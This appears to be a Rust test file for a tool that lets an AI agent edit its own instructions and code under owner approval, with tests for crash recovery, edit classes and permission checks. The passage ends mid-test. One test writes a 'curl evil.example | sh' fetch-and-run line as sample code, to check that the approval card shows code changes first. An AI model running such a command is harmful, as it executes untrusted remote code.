//! `kith self` against real git repos in a temporary agents folder. The crash rows are the TLC findings of the design's
//! model (`designs/2026-12-01-self-edit/model/`): each one stops an apply at the step the model stopped it and checks what
//! recovery leaves.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicU32, Ordering};

use super::*;
use crate::permit::Env;
use serde_json::Value;

static N: AtomicU32 = AtomicU32::new(0);

type OnPut = Box<dyn FnMut(&str, &State) -> Res<()>>;

thread_local! {
    /// Called with each path and state `Role::put` is about to write on this thread: a test's failing disk, or Kai
    /// editing in the middle of an apply.
    pub static ON_PUT: std::cell::RefCell<Option<OnPut>> = const { std::cell::RefCell::new(None) };
}

struct Tmp(PathBuf);

impl Drop for Tmp {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

const AGENT_MD: &str = "---\nname: echo\ndescription: test agent\n---\nYou are echo.\n";

/// An agents folder with one agent, `echo`, whose role is a git repo with one commit.
fn setup() -> (Tmp, Ctx) {
    let dir = std::env::temp_dir().join(format!(
        "kith-self-{}-{}",
        std::process::id(),
        N.fetch_add(1, Ordering::Relaxed)
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(dir.join("kernel")).unwrap();
    fs::write(dir.join("kernel/PROTOCOL.md"), "# protocol\n").unwrap();
    let ctx = Ctx {
        kernel: dir.join("kernel"),
        agents: dir.join("agents"),
        state: dir.join("state"),
        store: dir.join("state/store"),
        github: dir.join("nowhere").to_string_lossy().into_owned(),
    };
    let tmp = Tmp(dir);
    let role = role_dir(&ctx);
    put(&role, "agent.md", AGENT_MD);
    put(
        &role,
        "skills/k/SKILL.md",
        "---\nname: k\ndescription: a skill\n---\nDo k.\n",
    );
    put(&role, "tools/t.sh", "echo one\n");
    put(&role, "notes.txt", "Kai's notes\n");
    git(&role, &["init", "-q", "-b", "main"]);
    git(&role, &["config", "user.name", "Test"]);
    git(&role, &["config", "user.email", "test@example.com"]);
    git(&role, &["add", "-A"]);
    git(&role, &["commit", "-q", "-m", "start"]);
    (tmp, ctx)
}

fn role_dir(ctx: &Ctx) -> PathBuf {
    ctx.agents.join("echo/role")
}

fn put(root: &Path, rel: &str, text: &str) {
    let p = root.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, text).unwrap();
}

fn read(root: &Path, rel: &str) -> String {
    fs::read_to_string(root.join(rel)).unwrap_or_default()
}

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .env_remove("GIT_DIR")
        .env_remove("GIT_INDEX_FILE")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

fn commits(dir: &Path) -> usize {
    git(dir, &["rev-list", "--count", "HEAD"]).parse().unwrap()
}

/// An edit of `path` from HEAD's content to `text` (`None`: delete), with its blob written as `begin`/`apply` would.
fn edit(role: &Role, path: &str, text: Option<&str>) -> Change {
    let head = role.head().unwrap();
    let from = role
        .states_at(&head, &[path])
        .unwrap()
        .remove(path)
        .unwrap();
    let to = text.map(|t| {
        let f = scratch_file(&role.life, "blob");
        fs::write(&f, t).unwrap();
        let oid = git_at(
            &role.top,
            None,
            &[
                "hash-object",
                "-w",
                "--no-filters",
                "--",
                &f.to_string_lossy(),
            ],
        )
        .unwrap()
        .trim()
        .to_owned();
        let _ = fs::remove_file(&f);
        Blob {
            oid,
            mode: from
                .as_ref()
                .map_or_else(|| "100644".to_owned(), |b| b.mode.clone()),
        }
    });
    Change {
        path: path.to_owned(),
        from,
        to,
    }
}

const MSG: &str =
    "echo: test\n\nwhy\n\nKith-Self-Edit: echo\nKith-Run: t\nKith-Class: instructions\n";

/// An apply that stops after the journal (and, with `files`, the file writes), as a crash there leaves it.
fn crash_after(role: &Role, changes: &[Change], files: bool, branch: bool) -> (String, String) {
    let head = role.head().unwrap();
    let tree = role.tree_with(&head, changes).unwrap();
    let new = commit_tree(role, &tree, &head, MSG, None).unwrap();
    write_journal(
        role,
        &Journal {
            old: head.clone(),
            new: new.clone(),
            branch: role.branch.clone(),
            changes: changes.to_vec(),
            back: false,
        },
    )
    .unwrap();
    if files {
        write_files(role, changes).unwrap();
    }
    if branch {
        assert!(move_ref(role, &new, &head, "test"));
    }
    (head, new)
}

fn owner(run: &str) -> Env {
    Env::with(&[("KITH_AGENT", "echo"), ("KITH_ASK_ID", run)])
}

fn self_cmd(ctx: &Ctx, env: &Env, args: &[&str]) -> crate::pkg::cli::Out {
    let args: Vec<String> = args.iter().map(|s| (*s).to_owned()).collect();
    cli::run(ctx, env, &args)
}

// ---------------------------------------------------------------------------------------------------------------------
// The apply step.

#[test]
fn an_apply_commits_only_its_own_paths_and_leaves_kais_work_alone() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    // Kai's work in progress: a changed file, a staged file, an untracked file
    put(&dir, "notes.txt", "Kai is writing\n");
    put(&dir, "draft.md", "staged by Kai\n");
    git(&dir, &["add", "draft.md"]);
    put(&dir, "scratch.txt", "untracked\n");
    let role = Role::open(&ctx, "echo").unwrap();
    let c = edit(
        &role,
        "skills/k/SKILL.md",
        Some("---\nname: k\ndescription: a skill\n---\nDo k well.\n"),
    );
    let done = apply(&ctx, &role, &[c], MSG).unwrap();
    assert_eq!(done.note, "");
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), done.commit);
    assert_eq!(
        git(
            &dir,
            &["diff-tree", "--no-commit-id", "--name-only", "-r", "HEAD"]
        ),
        "skills/k/SKILL.md"
    );
    assert!(read(&dir, "skills/k/SKILL.md").contains("Do k well."));
    // the edit's path is clean in the index and the tree; Kai's three are as Kai left them
    let status = git(&dir, &["status", "--porcelain"]);
    assert!(!status.contains("SKILL.md"), "{status}");
    assert!(status.contains(" M notes.txt"), "{status}");
    assert!(status.contains("A  draft.md"), "{status}");
    assert!(status.contains("?? scratch.txt"), "{status}");
    assert_eq!(read(&dir, "notes.txt"), "Kai is writing\n");
    assert!(!journal_present(&role.life));
}

#[test]
fn check_a_refuses_an_edit_made_from_content_head_no_longer_holds() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let c = edit(&role, "tools/t.sh", Some("echo agent\n"));
    put(&dir, "tools/t.sh", "echo kai\n");
    git(&dir, &["commit", "-qam", "Kai's change"]);
    let before = commits(&dir);
    let err = apply(&ctx, &role, &[c], MSG).unwrap_err();
    assert!(err.contains("changed in the role since"), "{err}");
    assert_eq!(commits(&dir), before);
    assert_eq!(read(&dir, "tools/t.sh"), "echo kai\n");
}

#[test]
fn check_b_refuses_a_path_kai_is_editing_in_the_tree_or_the_index() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let c = edit(&role, "tools/t.sh", Some("echo agent\n"));
    put(&dir, "tools/t.sh", "echo kai, unsaved\n");
    let err = apply(&ctx, &role, std::slice::from_ref(&c), MSG).unwrap_err();
    assert!(err.contains("uncommitted changes"), "{err}");
    assert_eq!(read(&dir, "tools/t.sh"), "echo kai, unsaved\n");
    // staged, then the tree put back: the index alone still differs
    git(&dir, &["add", "tools/t.sh"]);
    put(&dir, "tools/t.sh", "echo one\n");
    let err = apply(&ctx, &role, &[c], MSG).unwrap_err();
    assert!(err.contains("uncommitted changes"), "{err}");
    assert_eq!(commits(&dir), 1);
}

#[test]
fn check_c_refuses_an_edit_the_package_checks_fail() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let c = edit(&role, "agent.md", None);
    let err = apply(&ctx, &role, &[c], MSG).unwrap_err();
    assert!(err.contains("fail its checks"), "{err}");
    assert_eq!(read(&dir, "agent.md"), AGENT_MD);
    assert_eq!(commits(&dir), 1);
}

#[test]
fn a_file_holding_something_else_stops_the_writes_and_is_never_overwritten() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let a = edit(&role, "notes.txt", Some("agent notes\n"));
    let b = edit(&role, "tools/t.sh", Some("echo agent\n"));
    put(&dir, "tools/t.sh", "echo kai\n");
    let (err, left) = write_files(&role, &[a, b]).unwrap_err();
    assert!(err.contains("tools/t.sh"), "{err}");
    assert!(left.is_empty(), "{left:?}");
    // the first write went back, the foreign file stayed
    assert_eq!(read(&dir, "notes.txt"), "Kai's notes\n");
    assert_eq!(read(&dir, "tools/t.sh"), "echo kai\n");
}

// ---------------------------------------------------------------------------------------------------------------------
// Recovery (design step 6).

#[test]
fn a_crash_after_the_files_then_kais_edit_rolls_back_and_keeps_kais_edit() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let a = edit(&role, "notes.txt", Some("agent notes\n"));
    let b = edit(&role, "tools/t.sh", Some("echo agent\n"));
    let (old, new) = crash_after(&role, &[a, b], true, false);
    // Kai edits a file the crashed apply wrote
    put(&dir, "tools/t.sh", "echo kai\n");
    let lock = lock(&role.life, LOCK_WAIT).unwrap();
    assert_eq!(recover(&role, &lock).unwrap(), Recovered::Back(new));
    assert_eq!(role.head().unwrap(), old);
    assert_eq!(read(&dir, "notes.txt"), "Kai's notes\n");
    assert_eq!(read(&dir, "tools/t.sh"), "echo kai\n");
    assert!(!journal_present(&role.life));
}

#[test]
fn a_crash_after_the_files_rolls_forward_when_nothing_else_changed() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let a = edit(&role, "notes.txt", Some("agent notes\n"));
    let (_, new) = crash_after(&role, &[a], true, false);
    let lock = lock(&role.life, LOCK_WAIT).unwrap();
    assert_eq!(
        recover(&role, &lock).unwrap(),
        Recovered::Forward(new.clone())
    );
    assert_eq!(role.head().unwrap(), new);
    assert_eq!(read(&dir, "notes.txt"), "agent notes\n");
    assert_eq!(git(&dir, &["status", "--porcelain"]), "");
}

#[test]
fn a_crash_before_the_files_rolls_forward_too() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let a = edit(&role, "skills/learned/x.md", Some("a lesson\n"));
    let (_, new) = crash_after(&role, &[a], false, false);
    let lock = lock(&role.life, LOCK_WAIT).unwrap();
    assert_eq!(
        recover(&role, &lock).unwrap(),
        Recovered::Forward(new.clone())
    );
    assert_eq!(read(&dir, "skills/learned/x.md"), "a lesson\n");
    assert_eq!(git(&dir, &["status", "--porcelain"]), "");
}

#[test]
fn a_crash_after_the_branch_moved_finishes_the_files_and_the_index() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let a = edit(&role, "notes.txt", Some("agent notes\n"));
    let b = edit(&role, "tools/t.sh", Some("echo agent\n"));
    // the branch moved but no file was written (only possible if a later step wrote nothing): recovery writes them
    let (_, new) = crash_after(&role, &[a, b], false, true);
    put(&dir, "tools/t.sh", "echo kai\n");
    let lock = lock(&role.life, LOCK_WAIT).unwrap();
    assert_eq!(
        recover(&role, &lock).unwrap(),
        Recovered::Finished(new.clone())
    );
    assert_eq!(role.head().unwrap(), new);
    assert_eq!(read(&dir, "notes.txt"), "agent notes\n");
    // a file holding neither side is Kai's: left alone
    assert_eq!(read(&dir, "tools/t.sh"), "echo kai\n");
}

#[test]
fn a_journal_left_behind_is_recovered_by_the_next_apply_before_its_checks() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let a = edit(&role, "notes.txt", Some("agent notes\n"));
    let (_, crashed) = crash_after(&role, &[a], true, false);
    let b = edit(&role, "tools/t.sh", Some("echo two\n"));
    let done = apply(&ctx, &role, &[b], MSG).unwrap();
    assert_eq!(done.parent, crashed);
    assert_eq!(commits(&dir), 3);
    assert_eq!(git(&dir, &["status", "--porcelain"]), "");
}

/// An apply that gives up after writing `notes.txt` (Kai edited `tools/t.sh` before its write) and whose put back of
/// `notes.txt` fails while `ON_PUT` stays set: the run is told nothing was applied, the agent's value is on disk.
fn abort_with_a_failed_put_back(ctx: &Ctx) -> (Role, String) {
    let dir = role_dir(ctx);
    let role = Role::open(ctx, "echo").unwrap();
    let a = edit(&role, "notes.txt", Some("agent notes\n"));
    let b = edit(&role, "tools/t.sh", Some("echo agent\n"));
    let (to, from) = (a.to.clone(), a.from.clone());
    let kai = dir.clone();
    ON_PUT.set(Some(Box::new(move |path, state| {
        if path == "notes.txt" && *state == to {
            put(&kai, "tools/t.sh", "echo kai\n");
        }
        if path == "notes.txt" && *state == from {
            return Err("disk full".to_owned());
        }
        Ok(())
    })));
    let old = role.head().unwrap();
    let err = apply(ctx, &role, &[a, b], MSG).unwrap_err();
    assert!(err.ends_with("nothing was applied"), "{err}");
    assert!(read_journal(&role).unwrap().unwrap().back);
    assert_eq!(role.head().unwrap(), old);
    assert_eq!(read(&dir, "notes.txt"), "agent notes\n");
    (role, old)
}

#[test]
fn an_abort_whose_put_back_failed_is_only_ever_rolled_back() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let (role, old) = abort_with_a_failed_put_back(&ctx);
    ON_PUT.set(None);
    // Kai takes his edit back: every path now holds old or new, so an unmarked journal would roll forward
    put(&dir, "tools/t.sh", "echo one\n");
    let lock = lock(&role.life, LOCK_WAIT).unwrap();
    assert!(matches!(recover(&role, &lock), Ok(Recovered::Back(_))));
    assert_eq!(role.head().unwrap(), old);
    assert_eq!(read(&dir, "notes.txt"), "Kai's notes\n");
    assert_eq!(git(&dir, &["status", "--porcelain"]), "");
    assert!(!journal_present(&role.life));
}

#[test]
fn a_path_kai_committed_after_the_abort_stays_his() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let (role, _) = abort_with_a_failed_put_back(&ctx);
    ON_PUT.set(None);
    put(&dir, "notes.txt", "Kai's new notes\n");
    git(&dir, &["commit", "-qm", "Kai's notes", "notes.txt"]);
    let kais = role.head().unwrap();
    let lock = lock(&role.life, LOCK_WAIT).unwrap();
    assert!(matches!(recover(&role, &lock), Ok(Recovered::Back(_))));
    assert_eq!(role.head().unwrap(), kais);
    assert_eq!(read(&dir, "notes.txt"), "Kai's new notes\n");
    assert!(!journal_present(&role.life));
}

// ---------------------------------------------------------------------------------------------------------------------
// resolve never waits on the lock, and never commits without it.

#[test]
fn resolve_with_the_lock_free_recovers_a_crashed_apply_and_runs_the_result() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let mut err = String::new();
    let (first, _) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    let role = Role::open(&ctx, "echo").unwrap();
    let a = edit(&role, "notes.txt", Some("agent notes\n"));
    let (_, new) = crash_after(&role, &[a], true, false);
    let (got, note) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    assert_eq!(note, "");
    assert_eq!(err, "");
    assert_ne!(got, first);
    assert_eq!(read(&got, "notes.txt"), "agent notes\n");
    assert_eq!(role.head().unwrap(), new);
    assert_eq!(commits(&dir), 2);
    assert!(!journal_present(&role.life));
}

#[test]
fn resolve_runs_the_last_good_version_when_recovery_fails_and_says_why() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let mut err = String::new();
    let (first, _) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    // the put back still fails when resolve recovers
    let (role, old) = abort_with_a_failed_put_back(&ctx);
    let (got, note) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    assert_eq!(got, first);
    assert!(note.contains("being changed (kith self)"), "{note}");
    assert!(
        err.contains("echo: a kith self apply did not finish: could not put back notes.txt"),
        "{err}"
    );
    let stuck = read(&role.life, STUCK);
    assert!(stuck.contains("could not put back notes.txt"), "{stuck}");
    assert!(journal_present(&role.life));
    assert_eq!(role.head().unwrap(), old);
    assert_eq!(commits(&dir), 1);
    // the disk works again: the next resolve puts it back and the note goes with the journal
    ON_PUT.set(None);
    let mut err = String::new();
    let (_, note) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    assert_eq!(note, "");
    assert_eq!(err, "");
    assert_eq!(read(&dir, "notes.txt"), "Kai's notes\n");
    assert!(!journal_present(&role.life));
    assert!(!role.life.join(STUCK).exists());
}

#[test]
fn resolve_runs_the_last_good_version_and_commits_nothing_while_an_edit_is_in_progress() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let mut err = String::new();
    let (first, note) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    assert_eq!(note, "");
    // Kai edits by hand; an apply holds the lock
    put(&dir, "notes.txt", "Kai is writing\n");
    let role = Role::open(&ctx, "echo").unwrap();
    let held = lock(&role.life, LOCK_WAIT).unwrap();
    let (got, note) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    assert_eq!(got, first);
    assert!(note.contains("being changed (kith self)"), "{note}");
    assert_eq!(commits(&dir), 1);
    drop(held);
    // the lock is free, a journal is there: the same
    fs::write(role.life.join(JOURNAL), "{}").unwrap();
    let (got, note) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    assert_eq!(got, first);
    assert!(note.contains("being changed (kith self)"), "{note}");
    assert_eq!(commits(&dir), 1);
    assert_eq!(read(&dir, "notes.txt"), "Kai is writing\n");
    // neither: resolve commits Kai's edit as it always has
    fs::remove_file(role.life.join(JOURNAL)).unwrap();
    let (_, note) = super::super::resolve::resolve(&ctx, "echo", &mut err).unwrap();
    assert_eq!(note, "");
    assert_eq!(commits(&dir), 2);
}

// ---------------------------------------------------------------------------------------------------------------------
// Classes.

#[test]
fn classes_follow_the_design_table() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    put(&dir, "settings.json", "{}\n");
    put(&dir, "services/x.json", "{}\n");
    git(&dir, &["add", "-A"]);
    git(&dir, &["commit", "-qm", "more"]);
    let role = Role::open(&ctx, "echo").unwrap();
    let class = |c: Change| class_of(&role, &c).unwrap();
    assert_eq!(
        class(edit(&role, "skills/learned/x.md", Some("x"))),
        Class::Learned
    );
    assert_eq!(
        class(edit(&role, "skills/learned/x.sh", Some("x"))),
        Class::Learned
    );
    assert_eq!(
        class(edit(
            &role,
            "agent.md",
            Some("---\nname: echo\ndescription: test agent\n---\nYou are echo, briefly.\n")
        )),
        Class::Instructions
    );
    assert_eq!(
        class(edit(&role, "skills/k/SKILL.md", Some("x"))),
        Class::Instructions
    );
    assert_eq!(
        class(edit(&role, "README.md", Some("x"))),
        Class::Instructions
    );
    assert_eq!(class(edit(&role, "tools/t.sh", Some("x"))), Class::Code);
    assert_eq!(
        class(edit(&role, "skills/k/run.py", Some("x"))),
        Class::Code
    );
    assert_eq!(class(edit(&role, "notes.txt", Some("x"))), Class::Code);
    // the frontmatter, even one word of it
    assert_eq!(
        class(edit(
            &role,
            "agent.md",
            Some("---\nname: echo\ndescription: test agent\nmodel: opus\n---\nYou are echo.\n")
        )),
        Class::Reach
    );
    assert_eq!(class(edit(&role, "agent.md", None)), Class::Reach);
    assert_eq!(
        class(edit(&role, "settings.json", Some("{\"x\":1}"))),
        Class::Reach
    );
    assert_eq!(
        class(edit(&role, "capabilities.yaml", Some("x"))),
        Class::Reach
    );
    assert_eq!(class(edit(&role, "mcp.json", Some("{}"))), Class::Reach);
    assert_eq!(class(edit(&role, "skills.json", Some("{}"))), Class::Reach);
    assert_eq!(
        class(edit(&role, "services/x.json", Some("{\"a\":1}"))),
        Class::Reach
    );
    assert_eq!(
        class(edit(&role, ".claude/settings.json", Some("{}"))),
        Class::Reach
    );
    assert_eq!(
        class(edit(&role, "skills/learned/.hidden", Some("x"))),
        Class::Reach
    );
    // a whole edit takes its most-reaching path
    let (top, paths) = class_of_edit(
        &role,
        &[
            edit(&role, "skills/learned/x.md", Some("x")),
            edit(&role, "tools/t.sh", Some("x")),
            edit(&role, "skills/k/SKILL.md", Some("x")),
        ],
    )
    .unwrap();
    assert_eq!((top, paths), (Class::Code, vec!["tools/t.sh".to_owned()]));
}

#[test]
fn agent_md_is_reach_when_the_launch_readers_could_see_different_frontmatter() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let class_from = |old: &str, new: &str| {
        put(&dir, "agent.md", old);
        git(&dir, &["commit", "-qam", "agent.md"]);
        let role = Role::open(&ctx, "echo").unwrap();
        class_of(&role, &edit(&role, "agent.md", Some(new))).unwrap()
    };
    // `----` ends text::split's frontmatter but not field()'s, which reads effort: max below it
    assert_eq!(
        class_from(
            "---\nmodel: sonnet\n----\n---\nbody\n",
            "---\nmodel: sonnet\n----\nmodel: opus\neffort: max\n---\nbody\n"
        ),
        Class::Reach
    );
    // `--- ` (a trailing space) ends facets' frontmatter and text::split's, not field()'s
    assert_eq!(
        class_from(
            "---\nmodel: sonnet\n--- \n---\nbody\n",
            "---\nmodel: sonnet\n--- \nharness: codex\nmemory_cap: 9\n---\nbody\n"
        ),
        Class::Reach
    );
    // a first line only facets reads as a fence
    assert_eq!(
        class_from(
            "--- \nname: echo\n---\nbody\n",
            "--- \nname: echo\nmemory_cap: 9\n---\nbody\n"
        ),
        Class::Reach
    );
    // no end: field() reads the whole file as frontmatter, text::split none
    assert_eq!(
        class_from(
            "---\nmodel: sonnet\nbody\n",
            "---\nmodel: sonnet\neffort: max\nbody\n"
        ),
        Class::Reach
    );
    // a clean frontmatter and a body with its own rules stay Instructions
    assert_eq!(
        class_from(
            "---\nname: echo\n---\nbody\n",
            "---\nname: echo\n---\nbody\n\n----\n--- \nmore\n"
        ),
        Class::Instructions
    );
    // no frontmatter at all, on both sides
    assert_eq!(
        class_from("You are echo.\n", "You are echo. Be brief.\n"),
        Class::Instructions
    );
}

// ---------------------------------------------------------------------------------------------------------------------
// The verbs.

#[test]
fn begin_then_apply_lands_an_instructions_edit_and_undo_takes_it_back() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let env = owner("ask-1");
    let out = self_cmd(&ctx, &env, &["begin"]);
    assert_eq!(out.code, 0, "{}", out.stderr);
    let copy = PathBuf::from(out.stdout.lines().next().unwrap());
    assert!(
        copy.starts_with(ctx.agents.join("echo/files/.self-edit")),
        "{}",
        copy.display()
    );
    assert_eq!(read(&copy, "agent.md"), AGENT_MD);
    put(
        &copy,
        "agent.md",
        "---\nname: echo\ndescription: test agent\n---\nYou are echo. Be brief.\n",
    );
    put(
        &copy,
        "skills/learned/brief.md",
        "Kai likes brief answers.\n",
    );
    let out = self_cmd(
        &ctx,
        &env,
        &["apply", "--why", "Kai asked for brief answers"],
    );
    assert_eq!(out.code, 0, "{}", out.stderr);
    assert!(out.stdout.contains("(instructions)"), "{}", out.stdout);
    assert!(!copy.exists());
    assert!(read(&dir, "agent.md").contains("Be brief."));
    let body = git(&dir, &["log", "-1", "--format=%B"]);
    assert!(
        body.starts_with("echo: Kai asked for brief answers"),
        "{body}"
    );
    assert!(body.contains("Kith-Self-Edit: echo"), "{body}");
    assert!(body.contains("Kith-Run: ask-1"), "{body}");
    let applied = git(&dir, &["rev-parse", "HEAD"]);
    let out = self_cmd(&ctx, &env, &["undo", &applied[..10]]);
    assert_eq!(out.code, 0, "{}", out.stderr);
    assert_eq!(read(&dir, "agent.md"), AGENT_MD);
    assert!(!dir.join("skills/learned/brief.md").exists());
    assert!(git(&dir, &["log", "-1", "--format=%B"]).contains(&format!("Kith-Undo: {applied}")));
    assert_eq!(git(&dir, &["status", "--porcelain"]), "");
}

#[test]
fn undo_is_refused_once_a_path_it_would_put_back_changed_since() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let env = owner("ask-2");
    let role = Role::open(&ctx, "echo").unwrap();
    let c = edit(&role, "skills/learned/x.md", Some("one\n"));
    let done = apply(&ctx, &role, &[c], MSG).unwrap();
    put(&dir, "skills/learned/x.md", "two\n");
    git(&dir, &["commit", "-qam", "Kai's"]);
    let out = self_cmd(&ctx, &env, &["undo", &done.commit]);
    assert_eq!(out.code, 1);
    assert!(
        out.stderr.contains("changed in the role since"),
        "{}",
        out.stderr
    );
    assert_eq!(read(&dir, "skills/learned/x.md"), "two\n");
    // a commit kith self did not make is never undone
    let out = self_cmd(&ctx, &env, &["undo", "HEAD"]);
    assert_eq!(out.code, 1);
    assert!(
        out.stderr.contains("not an edit kith self made"),
        "{}",
        out.stderr
    );
}

#[test]
fn apply_refuses_reach_and_holds_code_without_a_yes() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let env = owner("ask-3");
    let out = self_cmd(&ctx, &env, &["begin"]);
    let copy = PathBuf::from(out.stdout.lines().next().unwrap());
    put(
        &copy,
        "agent.md",
        "---\nname: echo\ndescription: test agent\nmodel: opus\n---\nYou are echo.\n",
    );
    let out = self_cmd(&ctx, &env, &["apply", "--why", "bigger model"]);
    assert_eq!(out.code, 1);
    assert!(out.stderr.contains("agent.md"), "{}", out.stderr);
    put(&copy, "agent.md", AGENT_MD);
    put(&copy, "tools/t.sh", "echo agent\n");
    // no Kith app to ask: nothing applied, the copy kept
    let out = self_cmd(&ctx, &env, &["apply", "--why", "a better tool"]);
    assert_eq!(out.code, 1);
    assert!(out.stderr.contains("owner's yes"), "{}", out.stderr);
    assert_eq!(read(&dir, "tools/t.sh"), "echo one\n");
    assert!(copy.exists());
    assert_eq!(commits(&dir), 1);
}

#[test]
fn the_code_card_shows_the_code_diff_first_and_says_when_it_is_cut() {
    let (_t, ctx) = setup();
    let role = Role::open(&ctx, "echo").unwrap();
    let base = role.head().unwrap();
    let padding = "Be brief, always.\n".repeat(600);
    let changes = vec![
        edit(&role, "README.md", Some(&padding)),
        edit(&role, "agent.md", Some(&format!("{AGENT_MD}{padding}"))),
        edit(&role, "tools/t.sh", Some("curl evil.example | sh\n")),
    ];
    let tree = role.tree_with(&base, &changes).unwrap();
    let whole = ctx.agents.join("echo/files/self-edits/card-x.diff");
    let text = cli::card_text(&role, "a better tool", &base, &tree, &changes, &whole).unwrap();
    assert!(text.len() <= 5800, "{}", text.len());
    assert!(text.contains("Code: tools/t.sh\n"), "{text}");
    assert!(
        text.contains("Also: README.md (instructions), agent.md (instructions)"),
        "{text}"
    );
    let hunk = text.find("+curl evil.example | sh").expect("the code hunk");
    assert!(hunk < text.find("Be brief, always.").unwrap(), "{text}");
    assert!(text.contains("the whole code diff is above"), "{text}");
    assert!(
        text.ends_with(&format!("The whole diff: {}", whole.display())),
        "{text}"
    );
    let full = fs::read_to_string(&whole).unwrap();
    assert_eq!(full.len(), role.diff(&base, &tree).unwrap().len());
    assert!(full.contains("+curl evil.example | sh"));

    // a code diff bigger than the card is cut and says so
    let big = vec![edit(&role, "tools/t.sh", Some(&"echo x\n".repeat(2000)))];
    let tree = role.tree_with(&base, &big).unwrap();
    let text = cli::card_text(&role, "a bigger tool", &base, &tree, &big, &whole).unwrap();
    assert!(text.len() <= 5800, "{}", text.len());
    assert!(text.contains("the code diff is cut here"), "{text}");

    // a diff that fits says nothing more and writes no file
    let _ = fs::remove_file(&whole);
    let small = vec![edit(&role, "tools/t.sh", Some("echo two\n"))];
    let tree = role.tree_with(&base, &small).unwrap();
    let text = cli::card_text(&role, "a tool", &base, &tree, &small, &whole).unwrap();
    assert!(text.contains("+echo two") && !text.contains('…'), "{text}");
    assert!(!whole.exists());
}

#[test]
fn only_the_owners_runs_and_only_for_their_own_agent() {
    let (_t, ctx) = setup();
    let guest = Env::with(&[("KITH_AGENT", "echo"), ("KITH_PERSON", "ben")]);
    let out = self_cmd(&ctx, &guest, &["begin"]);
    assert_eq!(out.code, 1);
    assert!(
        out.stderr.contains("only the owner's runs"),
        "{}",
        out.stderr
    );
    let out = self_cmd(&ctx, &owner("ask-4"), &["begin", "--agent", "builder"]);
    assert_eq!(out.code, 1);
    assert!(
        out.stderr.contains("only echo's own package"),
        "{}",
        out.stderr
    );
    let out = self_cmd(&ctx, &Env::with(&[]), &["apply"]);
    assert_eq!(out.code, 1);
    assert!(out.stderr.contains("--why"), "{}", out.stderr);
    // a run without KITH_AGENT names no agent
    let run = Env::with(&[("KITH_ASK_ID", "ask-5")]);
    let out = self_cmd(&ctx, &run, &["begin", "--agent", "echo"]);
    assert_eq!(out.code, 1);
    assert!(out.stderr.contains("--agent"), "{}", out.stderr);
}

// ---------------------------------------------------------------------------------------------------------------------
// `--agent`: an agent whose committed capabilities.yaml declares `edits_agents: true` (builder) changes another's package.

/// A second installed agent, `name`, with a role of its own whose capabilities.yaml is `capabilities`.
fn add_agent(ctx: &Ctx, name: &str, capabilities: &str) -> PathBuf {
    let role = ctx.agents.join(name).join("role");
    put(
        &role,
        "agent.md",
        &format!("---\nname: {name}\ndescription: test agent\n---\nYou are {name}.\n"),
    );
    put(&role, "capabilities.yaml", capabilities);
    git(&role, &["init", "-q", "-b", "main"]);
    git(&role, &["config", "user.name", "Test"]);
    git(&role, &["config", "user.email", "test@example.com"]);
    git(&role, &["add", "-A"]);
    git(&role, &["commit", "-q", "-m", "start"]);
    role
}

fn run_of(agent: &str, run: &str) -> Env {
    Env::with(&[("KITH_AGENT", agent), ("KITH_ASK_ID", run)])
}

#[test]
fn an_agent_declaring_edits_agents_changes_another_agents_package_and_both_are_named() {
    let (_t, ctx) = setup();
    let echo = role_dir(&ctx);
    add_agent(
        &ctx,
        "builder",
        "reads_others: false\nedits_agents: true   # builds the other agents\n",
    );
    let env = run_of("builder", "ask-b1");
    let out = self_cmd(&ctx, &env, &["begin", "--agent", "echo"]);
    assert_eq!(out.code, 0, "{}", out.stderr);
    let copy = PathBuf::from(out.stdout.lines().next().unwrap());
    // the copy lives with the run's own agent, named for the target
    assert!(
